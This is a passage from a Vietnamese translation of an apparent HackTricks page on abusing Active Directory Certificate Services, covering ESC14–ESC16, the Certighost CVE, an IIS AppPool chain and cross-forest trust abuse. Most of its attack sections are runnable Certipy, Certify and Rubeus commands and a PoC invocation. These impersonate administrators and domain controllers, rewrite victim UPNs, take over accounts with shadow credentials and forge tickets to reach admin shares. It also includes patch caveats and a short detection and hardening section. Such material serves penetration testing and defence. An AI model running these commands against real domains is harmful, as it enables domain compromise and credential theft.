Tính bảo mật của các ánh xạ này phụ thuộc vào các mã định danh trong ánh xạ. Microsoft phân loại các ánh xạ dựa trên tên email hoặc chủ thể, bao gồm `X509:<RFC822>`, là **yếu**. Trong chế độ Thực thi đầy đủ, chứng chỉ không có ánh xạ mạnh sẽ bị từ chối; bản cập nhật bảo mật Windows tháng 9 năm 2025 đã loại bỏ tùy chọn quay lại chế độ Tương thích. Do đó, chỉ riêng ánh xạ yếu hiện không phải là cách giả mạo danh tính đáng tin cậy. Hãy kiểm tra mức bản vá thực tế của bộ điều khiển miền và cách xử lý ánh xạ chứng chỉ trước khi đánh giá tình huống ánh xạ yếu. Quyền ghi vào `altSecurityIdentities` là một đầu mối riêng: kẻ tấn công có chứng chỉ đáng tin cậy phù hợp có thể thêm ánh xạ tường minh **mạnh** , tùy thuộc vào quyền hiệu lực và việc xác thực chứng chỉ. Xem [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) và [nghiên cứu ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Các lỗi xác thực bằng chứng chỉ cũng cần được chẩn đoán: tài khoản đích bị vô hiệu hóa hoặc mật khẩu hết hạn có thể ngăn đăng nhập ngay cả khi bản thân chứng chỉ vẫn còn hiệu lực.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Kịch bản lạm dụng

ESC14 nhắm vào **các ánh xạ chứng chỉ tường minh** trong Active Directory (AD), cụ thể là thuộc tính `altSecurityIdentities`. Nếu thuộc tính này được thiết lập (theo thiết kế hoặc do cấu hình sai), kẻ tấn công có thể giả mạo tài khoản bằng cách xuất trình chứng chỉ khớp với ánh xạ.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Kịch bản A: Kẻ tấn công có thể ghi vào `altSecurityIdentities`

 **Điều kiện tiên quyết**: Kẻ tấn công có quyền ghi vào thuộc tính `altSecurityIdentities` của tài khoản đích hoặc có quyền cấp quyền đó dưới dạng một trong các quyền sau trên đối tượng AD đích:  
- Ghi thuộc tính `altSecurityIdentities`  
- Ghi thuộc tính `Public-Information`  
- Ghi thuộc tính (tất cả)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Chủ sở hữu*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Kịch bản B: Đích có ánh xạ yếu qua X509RFC822 (Email)

- **Điều kiện tiên quyết mang tính lịch sử/có điều kiện**: Đích có ánh xạ X509RFC822 yếu trong `altSecurityIdentities`, kẻ tấn công có thể chỉnh sửa thuộc tính `mail` của người đăng ký, của người đăng ký chứng chỉ, và mẫu phù hợp bao gồm email đó trong chứng chỉ xác thực máy khách mà không có liên kết SID xung đột. Việc xác thực cũng đòi hỏi môi trường vẫn chấp nhận ánh xạ yếu; chế độ Thực thi đầy đủ từ chối các ánh xạ chứng chỉ chỉ có ánh xạ yếu. Chỉ riêng thuộc tính `mail` có thể ghi được mới chỉ là một đầu mối.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Kịch bản C: Đích có ánh xạ X509IssuerSubject

- **Điều kiện tiên quyết**: Đích có ánh xạ tường minh X509IssuerSubject yếu trong `altSecurityIdentities`. Kẻ tấn công có thể đặt thuộc tính `cn` hoặc `dNSHostName` trên một principal nạn nhân sao cho khớp với chủ thể của ánh xạ X509IssuerSubject của đích. Sau đó, kẻ tấn công có thể đăng ký chứng chỉ dưới danh tính nạn nhân và dùng chứng chỉ này để xác thực dưới danh tính đích.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Kịch bản D: Đích có ánh xạ X509SubjectOnly

- **Điều kiện tiên quyết**: Đối tượng đích có ánh xạ tường minh X509SubjectOnly yếu trong `altSecurityIdentities`. Kẻ tấn công có thể đặt thuộc tính `cn` hoặc `dNSHostName` trên principal nạn nhân để khớp với chủ thể trong ánh xạ X509SubjectOnly của đối tượng đích. Sau đó, kẻ tấn công có thể đăng ký chứng chỉ với danh nghĩa nạn nhân và dùng chứng chỉ này để xác thực với danh nghĩa đối tượng đích.
### <span class="translation-source-anchor" id="concrete-operations"></span>các thao tác cụ thể
#### <span class="translation-source-anchor" id="scenario-a"></span>Kịch bản A

Yêu cầu chứng chỉ từ mẫu chứng chỉ `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Lưu và chuyển đổi chứng chỉ

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Xác thực (bằng chứng chỉ)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Dọn dẹp (không bắt buộc)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Để biết các phương thức tấn công cụ thể hơn trong nhiều kịch bản tấn công khác nhau, vui lòng tham khảo: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>Chính sách ứng dụng EKUwu (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Giải thích

[Nghiên cứu ESC15 ban đầu](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) giải thích cách các chính sách ứng dụng được cung cấp trong yêu cầu cho mẫu V1 có thể ghi đè Extended Key Usage đã cấu hình trên một **CA cấp phát chưa được vá**.<sup>[[15]](#references)</sup> Ứng viên cũng cần có một mẫu đã công bố, cho phép đăng ký, chấp nhận các thuộc tính chủ thể/yêu cầu cần thiết và không có bước phê duyệt hoặc chữ ký nào ngăn chặn. Chỉ riêng quyền đăng ký không chứng minh được việc khai thác. Việc sử dụng Certificate Request Agent cũng có thể phụ thuộc vào một mẫu thứ hai phù hợp và các hạn chế đối với enrollment agent; hãy xác nhận trạng thái bản vá của CA và kết quả cấp phát trước khi khẳng định có thể dùng con đường đó.

### <span class="translation-source-anchor" id="abuse-7"></span>Khai thác

Tài liệu [về nâng quyền của Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) có các ví dụ sử dụng chi tiết hơn.<sup>[[14]](#references)</sup>


Lệnh `find` của Certipy có thể giúp xác định các mẫu V1 có khả năng bị ESC15 khai thác nếu CA chưa được vá.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Kịch bản A: Mạo danh trực tiếp qua Schannel

**Bước 1: Yêu cầu chứng chỉ, chèn chính sách ứng dụng "Client Authentication" và UPN của đối tượng mục tiêu.** Kẻ tấn công `attacker@corp.local` nhắm vào `administrator@corp.local` bằng mẫu V1 "WebServer" (cho phép bên đăng ký cung cấp chủ thể).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Mẫu V1 dễ bị tấn công, với tùy chọn "Enrollee supplies subject".
- `-application-policies 'Client Authentication'`: Chèn OID `1.3.6.1.5.5.7.3.2` vào phần mở rộng Application Policies của CSR.
- `-upn 'administrator@corp.local'`: Đặt UPN trong SAN để mạo danh.

**Bước 2: Xác thực qua Schannel (LDAPS) bằng chứng chỉ đã nhận được.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Tình huống B: Mạo danh PKINIT/Kerberos thông qua lạm dụng Enrollment Agent

**Bước 1: Yêu cầu chứng chỉ từ mẫu V1 (có tùy chọn "Enrollee supplies subject"), chèn Application Policy "Certificate Request Agent".** Chứng chỉ này dành cho kẻ tấn công (`attacker@corp.local`) để trở thành enrollment agent. Ở đây không chỉ định UPN cho danh tính của chính kẻ tấn công, vì mục tiêu là có được quyền năng của agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Chèn OID `1.3.6.1.4.1.311.20.2.1`.

**Bước 2: Dùng chứng chỉ "agent" để yêu cầu chứng chỉ thay mặt cho người dùng đặc quyền mục tiêu.** Đây là bước tương tự ESC3, sử dụng chứng chỉ ở Bước 1 làm chứng chỉ agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Bước 3: Xác thực với tư cách người dùng đặc quyền bằng chứng chỉ "on-behalf-of".**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Tắt Phần mở rộng Bảo mật trên CA (toàn cục)-ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Giải thích

**ESC16 (Nâng quyền thông qua việc thiếu phần mở rộng szOID_NTDS_CA_SECURITY_EXT)** mô tả việc CA tắt phần mở rộng SID **szOID_NTDS_CA_SECURITY_EXT** trên toàn CA. Đây là dấu hiệu cấu hình, không phải bằng chứng rằng chứng chỉ có thể xác thực với tư cách một tài khoản khác. Việc mạo danh còn đòi hỏi phải kiểm soát các thuộc tính hoặc ánh xạ của tài khoản liên quan, một mẫu xác thực ứng dụng khách có thể đăng ký và một đường dẫn ánh xạ chứng chỉ được bộ điều khiển miền hoặc dịch vụ thực tế chấp nhận. KDC đã được vá ở chế độ Thực thi đầy đủ sẽ từ chối chứng chỉ không có phần mở rộng SID, trừ khi chúng có một ánh xạ mạnh khác; quy trình Kerberos chỉ dùng UPN bên dưới áp dụng cho các KDC cũ hơn hoặc ở chế độ tương thích vẫn chấp nhận ánh xạ yếu. Xem [hướng dẫn của Microsoft về ánh xạ chứng chỉ và thực thi](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Bạn cũng có thể tham khảo bài viết này để tìm hiểu thêm về nguyên lý chi tiết:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Lạm dụng

Ví dụ Kerberos chỉ dùng UPN mang tính lịch sử sau đây dựa trên [tài liệu ESC16 của Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Ví dụ này yêu cầu KDC vẫn chấp nhận ánh xạ yếu được tạo ra; `StrongCertificateBindingEnforcement=1` không còn là tùy chọn ghi đè được hỗ trợ sau bản cập nhật bảo mật Windows ngày 9 tháng 9 năm 2025.<sup>[[14]](#references)</sup>

Để xác định liệu môi trường Active Directory Certificate Services (AD CS) có dễ bị tấn công bằng **ESC16** hay không

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Bước 1: Đọc UPN ban đầu của tài khoản nạn nhân (Không bắt buộc – để khôi phục).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Bước 2: Cập nhật UPN của tài khoản nạn nhân thành `sAMAccountName` của quản trị viên mục tiêu.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Bước 3: (Nếu cần) Lấy thông tin đăng nhập của tài khoản "nạn nhân" (ví dụ: qua Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Bước 4: Yêu cầu chứng chỉ với tư cách người dùng "nạn nhân" từ một mẫu xác thực ứng dụng khách mà tài khoản có thể đăng ký (ví dụ: "User") trên CA được cấu hình ESC16.** CA loại bỏ phần mở rộng bảo mật SID khỏi chứng chỉ được cấp, nhưng chỉ riêng điều này không xác lập được ánh xạ xác thực có thể sử dụng. Đặt biến môi trường bộ nhớ đệm thông tin xác thực Kerberos (lệnh shell):

```bash
export KRB5CCNAME=victim.ccache
```

Sau đó, yêu cầu chứng chỉ:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Bước 5: Khôi phục UPN của tài khoản "nạn nhân".**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Bước 6: Trên KDC cũ hơn hoặc ở chế độ tương thích chấp nhận kiểu ánh xạ yếu này, hãy xác thực với tư cách quản trị viên mục tiêu.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Giả mạo danh tính callback LDAP/LSA bằng cách thay thế (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Giải thích

**Certighost** khai thác **đường dẫn truy vấn / callback đăng ký AD CS** , trong đó CA tin cậy các thuộc tính yêu cầu do bên yêu cầu cung cấp để phân giải danh tính sẽ được đưa vào chứng chỉ đã cấp. Trong PoC công khai, yêu cầu được tạo có chứa:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: máy chủ/IP do kẻ tấn công kiểm soát mà CA sẽ kết nối đến
- **`rmd`**: **tên DNS của Domain Controller mục tiêu** cần giả mạo

Nếu CA thực hiện truy vấn đó, nó sẽ kết nối đến máy chủ của kẻ tấn công qua **SMB/LSA (`445`)** và **LDAP (`389`)**. Kẻ tấn công sử dụng một **tài khoản máy hợp lệ** (thường được tạo thông qua **`ms-DS-MachineAccountQuota`** mặc định) để phiên callback xác thực với tư cách một principal miền hợp lệ, nhưng các dịch vụ giả mạo trả về các thuộc tính danh tính của **DC mục tiêu** :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Nếu CA **không ràng buộc bằng mật mã danh tính được trả về với principal callback đã xác thực**, CA có thể cấp chứng chỉ cho **Domain Controller** dù phiên đã xác thực bằng tài khoản máy do kẻ tấn công kiểm soát. Điều này khiến lỗi này khác biệt về bản chất so với **Certifried**: thay vì viết lại các thuộc tính AD như `dNSHostName`, kẻ tấn công **thay thế dữ liệu danh tính trong quá trình phân giải callback của CA**.<sup>[[2]](#references)</sup>

**Điều kiện tiên quyết hữu ích:**

- **Thông tin xác thực miền** với đặc quyền thấp
- Có khả năng **tạo hoặc sử dụng lại tài khoản máy tính**
- Có thể kết nối mạng từ **CA** đến các **cổng `389` và `445`** do kẻ tấn công kiểm soát
- Đường dẫn yêu cầu CA dễ bị tấn công / chưa được vá (bản cập nhật Microsoft ngày **14 tháng 7 năm 2026** đã bổ sung **khả năng xác thực DC cho `cdc`** cùng với **phép so sánh SID đã phân giải**)

Sau đó, có thể dùng **`.pfx`** thu được cho **PKINIT**, tạo ra **`.ccache`** và, trong quy trình PoC được công bố, lấy được **NT hash của DC mục tiêu**, thường là đủ để **chiếm toàn bộ miền**.

### <span class="translation-source-anchor" id="abuse-9"></span>Khai thác

PoC công khai tự động hóa toàn bộ chuỗi:<sup>[[1]](#references)</sup>

1. Tạo hoặc sử dụng lại **tài khoản máy** do kẻ tấn công kiểm soát.
2. Khởi chạy **trình lắng nghe LDAP và SMB/LSA giả mạo** trên các cổng `389` và `445`.
3. Gửi yêu cầu chứng chỉ chứa các thuộc tính **`cdc`** và **`rmd`** do kẻ tấn công kiểm soát.
4. Để CA xác thực với các trình nghe giả mạo bằng tài khoản máy tính bị kiểm soát, nhưng trả lời các truy vấn danh tính bằng các thuộc tính của **DC mục tiêu** .
5. Nhận **chứng chỉ DC** do CA ký, rồi dùng nó cho **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Các cờ thời gian chạy hữu ích từ PoC:

- `--listener <ip>`: chỉ định rõ IP gọi ngược được quảng bá trong `cdc`
- `--computer-name <NAME$>`: dùng lại tài khoản máy tính hiện có thay vì tạo tài khoản mới

**Ghi chú vận hành:**

- PoC cần quyền **root** vì nó liên kết với **các cổng đặc quyền** `389` và `445`.
- Khai thác thành công sẽ ghi cục bộ một **`.pfx` DC** và **`.ccache` Kerberos** .
- Vì chứng chỉ ánh xạ tới **tài khoản Domain Controller**, các hành động tiếp theo có thể bao gồm **xác thực Kerberos bằng chứng chỉ**, **DCSync** và sử dụng lại **NT hash của máy tính** đã lấy được.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Đăng ký máy IIS AppPool để trở thành Administrator trên cùng máy chủ

Một pool IIS chạy bằng `ApplicationPoolIdentity` sử dụng **tài khoản máy tính** của máy chủ để truy cập ra ngoài vào các tài nguyên mạng. Do đó, thực thi mã với `IIS AppPool\<POOL>` vẫn có quyền thấp trong token cục bộ nhưng có thể gửi yêu cầu AD CS mà CA xác thực là `HOST$`; đây là chuyển đổi danh tính khi truy cập ra ngoài, không phải giả mạo danh tính token hay nâng quyền cục bộ kiểu Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Chuỗi này đòi hỏi máy chủ IIS đã tham gia miền, Enterprise CA có thể truy cập qua RPC, mẫu xác thực máy tính được phát hành mà máy tính có quyền đăng ký, hỗ trợ PKINIT, cùng khả năng kết nối tới KDC/SMB. Danh tính pool tùy chỉnh sẽ thay đổi principal khi truy cập ra ngoài, vì vậy hãy xác nhận pool thực sự dùng `ApplicationPoolIdentity` trước khi giả định đó là `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Đăng ký bằng khóa do kẻ tấn công kiểm soát

Tạo cặp khóa và CSR bên ngoài máy chủ IIS, đồng thời giữ lại khóa riêng. Chỉ gửi **CSR** từ worker bị xâm nhập. [PoC ASPX Certi-Bhai](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) khởi tạo `CertificateAuthority.Request`, đặt `CertificateTemplate:Machine`, gọi `ICertRequest::Submit` và trả về chứng chỉ đã cấp. Dùng chuỗi cấu hình CA `CAHOST\CA-NAME`; mẫu `Machine` thông thường tạo subject từ AD, nên không cần dữ liệu subject/SAN do bên yêu cầu cung cấp.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Kết hợp chứng chỉ được trả về với **khóa tương ứng đã giữ lại**. Lệnh `certutil -MergePFX machine_cert.cer machine_cert.pfx` chỉ hoạt động khi Windows đã có thể liên kết chứng chỉ với một khóa riêng có thể truy cập; với các tệp PEM riêng biệt, hãy tạo PKCS#12 một cách tường minh:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Dùng PFX cho PKINIT và giữ TGT máy tính được trả về ở dạng base64 thay vì tiêm nó ngay lập tức:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self kết hợp thay thế dịch vụ trên cùng máy chủ

S4U2Self cho phép một dịch vụ lấy vé **cho chính nó** có chứa dữ liệu ủy quyền của người dùng khác. Với TGT của máy tính, Rubeus có thể yêu cầu vé đó cho một người dùng có đặc quyền, đổi tên dịch vụ trong KRB-CRED được trả về thành CIFS rồi đưa vé vào. Đây là thủ thuật “ủy quyền cho chính mình” cục bộ: không cần S4U2Proxy hay mục nhập `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Vé được thay thế chỉ dùng được với các dịch vụ trên **cùng một tài khoản/khóa máy tính** (ở đây là CIFS trên `HOST`). Đây không phải là vé Administrator có thể tái sử dụng trên các máy khác trong miền. Ngoài ra, kết quả được minh họa là quyền truy cập SMB/hệ thống tệp với đặc quyền Administrator; để có được một tiến trình `NT AUTHORITY\SYSTEM` cục bộ vẫn cần thực hiện thêm một bước thực thi từ xa riêng.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Phát hiện và tăng cường bảo mật

- Trên CA, đối chiếu các sự kiện Certification Services **4886** (đã nhận yêu cầu) và **4887** (đã cấp) để phát hiện các yêu cầu bất thường dùng mẫu `Machine` từ tài khoản máy chủ IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Trên DC, sự kiện **4768** có các trường chứng chỉ khi sử dụng xác thực trước bằng chứng chỉ; hãy cảnh báo về các yêu cầu TGT PKINIT bất thường cho tài khoản máy chủ web. Tiếp đó, kiểm tra các yêu cầu **4769** liên quan đến danh tính giả mạo có đặc quyền và cùng máy chủ đó. Vì Rubeus `/altservice` sửa tên dịch vụ KRB-CRED ở phía máy khách, không yêu cầu tên dịch vụ 4769 ở phía DC phải là `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Tìm kiếm hoạt động `w3wp.exe` truy cập các điểm cuối RPC của CA, tạo tệp ASPX bất thường, truy cập các chia sẻ quản trị bằng xác thực Kerberos và trích xuất bí mật. Hạn chế quyền truy cập của tầng ứng dụng vào CA RPC/KDC/SMB khi có thể, đồng thời xóa quyền đăng ký chứng chỉ của máy tính hoặc các mẫu xác thực máy tính không cần thiết cho hoạt động.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Xâm phạm rừng bằng chứng chỉ: giải thích ở thể bị động

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Các CA bị xâm phạm phá vỡ mối tin cậy giữa các rừng

Cấu hình **đăng ký chứng chỉ liên rừng** được thực hiện tương đối đơn giản. **Chứng chỉ CA gốc** từ rừng tài nguyên được quản trị viên **công bố cho các rừng tài khoản** , còn chứng chỉ **CA doanh nghiệp** từ rừng tài nguyên được **thêm vào các vùng chứa `NTAuthCertificates` và AIA trong từng rừng tài khoản**. Nói rõ hơn, cách bố trí này trao cho **CA trong rừng tài nguyên quyền kiểm soát hoàn toàn** đối với mọi rừng khác mà CA đó quản lý PKI. Nếu CA này bị **kẻ tấn công xâm phạm**, chứng chỉ cho tất cả người dùng trong cả rừng tài nguyên lẫn các rừng tài khoản có thể bị **chúng làm giả**, từ đó phá vỡ ranh giới bảo mật của rừng.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Cấp quyền đăng ký chứng chỉ cho các chủ thể bên ngoài

Trong môi trường nhiều rừng, cần thận trọng với các CA doanh nghiệp **công bố mẫu chứng chỉ** cho phép **Authenticated Users hoặc các chủ thể bên ngoài** (người dùng/nhóm nằm ngoài rừng mà CA doanh nghiệp trực thuộc) có **quyền đăng ký chứng chỉ và chỉnh sửa**.\
Khi xác thực qua một mối tin cậy, AD thêm **SID Authenticated Users** vào mã thông báo của người dùng. Do đó, nếu một miền có CA doanh nghiệp với mẫu **cho phép Authenticated Users quyền đăng ký chứng chỉ**, người dùng từ một rừng khác có thể được phép **đăng ký mẫu đó**. Tương tự, nếu mẫu **cấp rõ ràng quyền đăng ký chứng chỉ cho một chủ thể bên ngoài**, thì **một quan hệ kiểm soát truy cập liên rừng sẽ được tạo ra**, cho phép một chủ thể từ rừng này **đăng ký một mẫu từ rừng khác**.

Cả hai kịch bản đều dẫn đến **mở rộng bề mặt tấn công** từ khu rừng này sang khu rừng khác. Kẻ tấn công có thể khai thác các thiết lập của mẫu chứng chỉ để giành thêm đặc quyền trong một miền khác.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Kho lưu trữ PoC CVE-2026-54121 của aniqfakhrul](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Phân tích kỹ thuật Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – Blog SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: Lạm dụng Active Directory Certificate Services](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, giao diện GUI BloodHound, các phương thức xác thực và yêu cầu mới cùng nhiều nội dung khác](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Thông tin xác thực bóng: Lạm dụng ánh xạ tài khoản Key Trust để chiếm đoạt tài khoản](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Câu chuyện về việc sử dụng sai Enhanced Key](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – Chuyển tiếp đến AD Certificate Services qua RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: Truy cập shell vào CA của ADCS bằng YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – Kỹ thuật lạm dụng ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – Kỹ thuật lạm dụng ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki Certipy – Leo thang đặc quyền (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: Không chỉ là một lỗ hổng AD CS ESC khác](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: Cấu hình sai và khai thác](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – Xem xét lại “Delegate 2 Thyself”](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – PoC đăng ký IIS AD CS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – Leo thang đặc quyền từ IIS AppPool thông qua điểm cuối RPC của AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – Danh tính nhóm ứng dụng](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Các thông số kỹ thuật mở của Microsoft – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – lệnh pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Dịch vụ chứng nhận kiểm toán](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Sự kiện 4768: Đã yêu cầu vé xác thực Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Sự kiện 4769: Đã yêu cầu vé dịch vụ Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – Bộ công cụ khai thác AD CS bằng PowerShell](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
